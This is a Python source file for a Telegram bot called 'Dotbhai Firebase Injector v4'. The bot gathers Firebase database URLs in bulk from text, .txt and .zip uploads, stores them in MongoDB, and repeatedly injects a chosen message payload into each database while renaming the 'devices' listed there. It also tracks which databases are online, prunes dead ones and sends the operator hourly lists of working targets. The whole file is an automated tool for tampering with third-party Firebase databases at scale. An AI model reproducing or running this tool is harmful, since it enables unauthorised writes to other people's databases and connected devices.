import asyncio
import io
import logging

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters,
)

from config import (
    BOT_TOKEN, OWNER_ID, INJECT_INTERVAL, REPORT_INTERVAL, MAX_FILE_MB,
)
from firebase_ops import (
    FirebaseClient, extract_firebase_urls, extract_urls_from_bytes, make_pin_payload,
)
from mongo_db import (
    init_mongo, get_settings, update_settings, bulk_add_databases,
    list_databases, update_db_stats, remove_dead_databases, clear_databases,
    count_databases,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("dotbhai-bot")

fb = FirebaseClient()

_loop_running = False
_loop_task: asyncio.Task | None = None


def is_owner(update: Update) -> bool:
    return OWNER_ID == 0 or update.effective_user.id == OWNER_ID


def short(url: str) -> str:
    return url.replace("https://", "").split(".")[0][:24]


def main_menu_kb():
    kb = [
        [InlineKeyboardButton("▶️ Start Auto Loop", callback_data="loop_start"),
         InlineKeyboardButton("⏹ Stop Loop", callback_data="loop_stop")],
        [InlineKeyboardButton("🚀 Run Once Now", callback_data="run_once")],
        [InlineKeyboardButton("📋 My DBs", callback_data="list_dbs"),
         InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("📤 Send Report Now", callback_data="report_now")],
        [InlineKeyboardButton("✏️ Set Device Name", callback_data="set_name"),
         InlineKeyboardButton("✏️ Set Sender", callback_data="set_sender")],
        [InlineKeyboardButton("✏️ Set Message", callback_data="set_msg"),
         InlineKeyboardButton("⏱ Set Interval", callback_data="set_interval")],
        [InlineKeyboardButton("🧹 Prune Dead DBs", callback_data="prune"),
         InlineKeyboardButton("🗑 Clear All DBs", callback_data="clear_dbs")],
    ]
    return InlineKeyboardMarkup(kb)


async def inject_all_once(notify_dead: bool = True, app=None):
    dbs = await list_databases(working_only=False)
    if not dbs:
        return "No databases saved yet. Send me Firebase URLs, .txt or .zip."

    s = await get_settings()
    payload = make_pin_payload(s["sender"], s["message"])
    new_name = s["device_name"]

    total_devices = 0
    total_success = 0
    dead_urls = []
    lines = []

    # Process DBs concurrently (batches of 10) so bulk DBs don't block
    sem_db = asyncio.Semaphore(10)

    async def handle_db(db):
        nonlocal total_devices, total_success
        url = db["url"]
        auth = db.get("auth")
        async with sem_db:
            try:
                r = await fb.process_db(url, auth, payload, new_name)
            except Exception as e:
                r = {"ok": False, "devices": 0, "success": 0, "stats": None, "err": str(e)}

        if not r["ok"]:
            dead_urls.append(url)
            await update_db_stats(url, {}, False)
            lines.append(f"• {short(url)} — ❌ dead")
        else:
            total_devices += r["devices"]
            total_success += r["success"]
            st = r.get("stats") or {}
            await update_db_stats(url, st, True)
            lines.append(
                f"• {short(url)} — {r['success']}/{r['devices']} "
                f"(T:{st.get('total', 0)} O:{st.get('online', 0)} F:{st.get('offline', 0)})"
            )

    await asyncio.gather(*(handle_db(db) for db in dbs))

    if dead_urls:
        await remove_dead_databases(dead_urls)
        if notify_dead and OWNER_ID and app:
            try:
                txt = "⚠️ <b>Dead Firebase(s) Auto-Removed</b>\n\n"
                txt += "\n".join(f"• <code>{u}</code>" for u in dead_urls)
                await app.bot.send_message(OWNER_ID, txt, parse_mode="HTML")
            except Exception as e:
                log.warning("Owner notify failed: %s", e)

    report = (
        f"✅ Cycle done — {total_success}/{total_devices} devices updated\n"
        + "\n".join(lines)
    )
    return report


async def auto_loop(app):
    global _loop_running
    log.info("Auto loop started")
    while _loop_running:
        try:
            rep = await inject_all_once(notify_dead=True, app=app)
            log.info("Loop report:\n%s", rep)
        except Exception as e:
            log.exception("Loop error: %s", e)
        try:
            interval = int((await get_settings()).get("interval", INJECT_INTERVAL))
        except Exception:
            interval = INJECT_INTERVAL
        await asyncio.sleep(max(10, interval))


async def build_report_text() -> str:
    dbs = await list_databases(working_only=True)
    lines = []
    for db in dbs:
        url = db["url"]
        st = db.get("stats") or {}
        if not st:
            st = await fb.fetch_stats(url, db.get("auth")) or {}
            await update_db_stats(url, st, True)
        total = st.get("total", 0)
        online = st.get("online", 0)
        offline = st.get("offline", 0)
        lines.append(
            f"TOTAL DEVICE - {total} | ONLINE - {online} | OFFLINE - {offline} \n{url}"
        )
    if not lines:
        return "No working Firebase DBs yet.\n"
    return "\n\n".join(lines)


async def hourly_report_loop(app):
    while True:
        try:
            await asyncio.sleep(REPORT_INTERVAL)
            text = await build_report_text()
            bio = io.BytesIO(text.encode("utf-8"))
            bio.name = "working_firebases.txt"
            if OWNER_ID:
                await app.bot.send_document(
                    chat_id=OWNER_ID,
                    document=bio,
                    caption="📦 Hourly Working Firebase Report",
                )
                log.info("Hourly report sent to owner")
        except asyncio.CancelledError:
            break
        except Exception as e:
            log.exception("Report loop error: %s", e)


async def add_urls_async(urls):
    if not urls:
        return 0, 0
    added = 0
    for i in range(0, len(urls), 500):
        chunk = urls[i:i + 500]
        added += await bulk_add_databases(chunk)
        await asyncio.sleep(0)
    return added, max(0, len(urls) - added)


async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    s = await get_settings()
    count = await count_databases()
    text = (
        "🤖 <b>Dotbhai Firebase Injector v4</b>\n\n"
        "Send me:\n"
        "• Bulk Firebase URLs (text — auto extracted)\n"
        "• .txt file with URLs\n"
        "• .zip file (all inner .txt/files scanned)\n\n"
        f"Saved DBs: <b>{count}</b>\n"
        f"Loop interval: <b>{s['interval']}s</b>\n"
        f"Hourly report: <b>{REPORT_INTERVAL // 60} min</b>\n"
        "Dead DBs auto-remove + owner ping.\n"
        "Hourly working-DB .txt sent to owner."
    )
    await update.message.reply_text(text, reply_markup=main_menu_kb(), parse_mode="HTML")


async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    text = update.message.text or ""
    mode = ctx.user_data.get("pending")

    if mode == "set_name":
        await update_settings({"device_name": text.strip()})
        ctx.user_data.pop("pending", None)
        await update.message.reply_text("✅ Device name updated.", reply_markup=main_menu_kb())
        return
    if mode == "set_sender":
        await update_settings({"sender": text.strip()})
        ctx.user_data.pop("pending", None)
        await update.message.reply_text("✅ Sender updated.", reply_markup=main_menu_kb())
        return
    if mode == "set_msg":
        await update_settings({"message": text})
        ctx.user_data.pop("pending", None)
        await update.message.reply_text("✅ Message updated.", reply_markup=main_menu_kb())
        return
    if mode == "set_interval":
        try:
            n = int(text.strip())
            if n < 10:
                raise ValueError
            await update_settings({"interval": n})
            ctx.user_data.pop("pending", None)
            await update.message.reply_text(f"✅ Interval set to {n}s.", reply_markup=main_menu_kb())
        except Exception:
            await update.message.reply_text("Send a number >= 10.")
        return

    urls = extract_firebase_urls(text)
    if not urls:
        await update.message.reply_text("No Firebase URLs found.")
        return

    # Immediate ack so user knows it's working (prevents crash perception on bulk)
    msg = await update.message.reply_text(f"⏳ Processing {len(urls)} URL(s)...")
    added, skipped = await add_urls_async(urls)
    total = await count_databases()
    await msg.edit_text(
        f"✅ Found {len(urls)} URLs | Added {added} new | Dups {skipped}\n"
        f"Total DBs in MongoDB: {total}"
    )


async def handle_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    doc = update.message.document
    if not doc:
        return
    size_mb = (doc.file_size or 0) / (1024 * 1024)
    if size_mb > MAX_FILE_MB:
        return await update.message.reply_text(f"File too big ({size_mb:.1f} MB > {MAX_FILE_MB} MB).")
    fn = (doc.file_name or "").lower()
    if not (fn.endswith(".zip") or fn.endswith(".txt")):
        return await update.message.reply_text("Send .txt or .zip only.")
    msg = await update.message.reply_text(f"⏳ Reading {doc.file_name}...")
    f = await doc.get_file()
    data = await f.download_as_bytearray()
    urls = extract_urls_from_bytes(bytes(data), doc.file_name or "")
    if not urls:
        return await msg.edit_text("No Firebase URLs found in file.")
    added, skipped = await add_urls_async(urls)
    total = await count_databases()
    await msg.edit_text(
        f"📄 <b>{doc.file_name}</b> scanned.\n"
        f"Found {len(urls)} URLs | Added {added} new | Dups {skipped}\n"
        f"Total DBs: {total}",
        parse_mode="HTML",
    )


async def button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global _loop_running, _loop_task
    if not is_owner(update):
        return
    q = update.callback_query
    await q.answer()
    data = q.data

    if data == "loop_start":
        if _loop_running:
            await q.message.reply_text("⚠️ Loop already running.")
            return
        _loop_running = True
        _loop_task = asyncio.create_task(auto_loop(ctx.application))
        await q.edit_message_text("▶️ Auto loop started.", reply_markup=main_menu_kb())
        return

    if data == "loop_stop":
        if not _loop_running:
            await q.message.reply_text("Loop not running.")
            return
        _loop_running = False
        if _loop_task and not _loop_task.done():
            _loop_task.cancel()
            _loop_task = None
        await q.edit_message_text("⏹ Loop stopped.", reply_markup=main_menu_kb())
        return

    if data == "run_once":
        await q.edit_message_text("⏳ Running injection once...", reply_markup=main_menu_kb())
        report = await inject_all_once(notify_dead=True, app=ctx.application)
        await q.message.reply_text(report[:3900])
        return

    if data == "list_dbs":
        dbs = await list_databases(working_only=False)
        if not dbs:
            await q.message.reply_text("No DBs saved.")
            return
        lines = []
        for d in dbs[:200]:
            st = d.get("stats") or {}
            lines.append(
                f"{'✅' if d.get('working', True) else '💀'} {d['url']} "
                f"T:{st.get('total', 0)} O:{st.get('online', 0)} F:{st.get('offline', 0)}"
            )
        txt = f"📋 DBs ({len(dbs)}):\n" + "\n".join(lines)
        if len(dbs) > 200:
            txt += "\n…truncated"
        await q.message.reply_text(txt[:3900])
        return

    if data == "set_name":
        ctx.user_data["pending"] = "set_name"
        await q.message.reply_text("Send new device name.")
        return
    if data == "set_sender":
        ctx.user_data["pending"] = "set_sender"
        await q.message.reply_text("Send new sender name.")
        return
    if data == "set_msg":
        ctx.user_data["pending"] = "set_msg"
        await q.message.reply_text("Send new message body.")
        return
    if data == "set_interval":
        ctx.user_data["pending"] = "set_interval"
        await q.message.reply_text("Send interval in seconds (>=10).")
        return

    if data == "stats":
        dbs = await list_databases(working_only=True)
        if not dbs:
            await q.message.reply_text("No working DBs.")
            return
        lines = []
        for db in dbs[:100]:
            st = db.get("stats") or {}
            lines.append(
                f"{short(db['url'])}: T:{st.get('total', 0)} O:{st.get('online', 0)} F:{st.get('offline', 0)}"
            )
        await q.message.reply_text("📊 Stats:\n" + "\n".join(lines)[:3900])
        return

    if data == "report_now":
        await q.edit_message_text("📤 Building report...", reply_markup=main_menu_kb())
        text = await build_report_text()
        bio = io.BytesIO(text.encode("utf-8"))
        bio.name = "working_firebases.txt"
        await q.message.reply_document(document=bio, caption="📦 Working Firebase Report")
        return

    if data == "prune":
        await q.edit_message_text("🧹 Pruning dead DBs...", reply_markup=main_menu_kb())
        dbs = await list_databases(working_only=False)
        dead = []
        for db in dbs:
            res = await fb.discover_devices(db["url"], db.get("auth"))
            if not res:
                dead.append(db["url"])
        if dead:
            await remove_dead_databases(dead)
            await q.message.reply_text("🗑 Removed:\n" + "\n".join(dead)[:3500])
            if OWNER_ID:
                try:
                    await ctx.application.bot.send_message(
                        OWNER_ID,
                        "⚠️ Dead DBs removed:\n" + "\n".join(f"• {u}" for u in dead)[:3500],
                    )
                except Exception:
                    pass
        else:
            await q.message.reply_text("✅ No dead DBs.")
        return

    if data == "clear_dbs":
        await clear_databases()
        await q.edit_message_text("🗑 All DBs cleared.", reply_markup=main_menu_kb())
        return


async def on_startup(app: Application):
    init_mongo()
    await get_settings()
    app.create_task(hourly_report_loop(app))
    log.info("Mongo initialized, hourly report loop started")


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN missing.")

    app = Application.builder().token(BOT_TOKEN).post_init(on_startup).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("menu", start))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_handler(CallbackQueryHandler(button))

    log.info("Dotbhai bot v4 booting...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
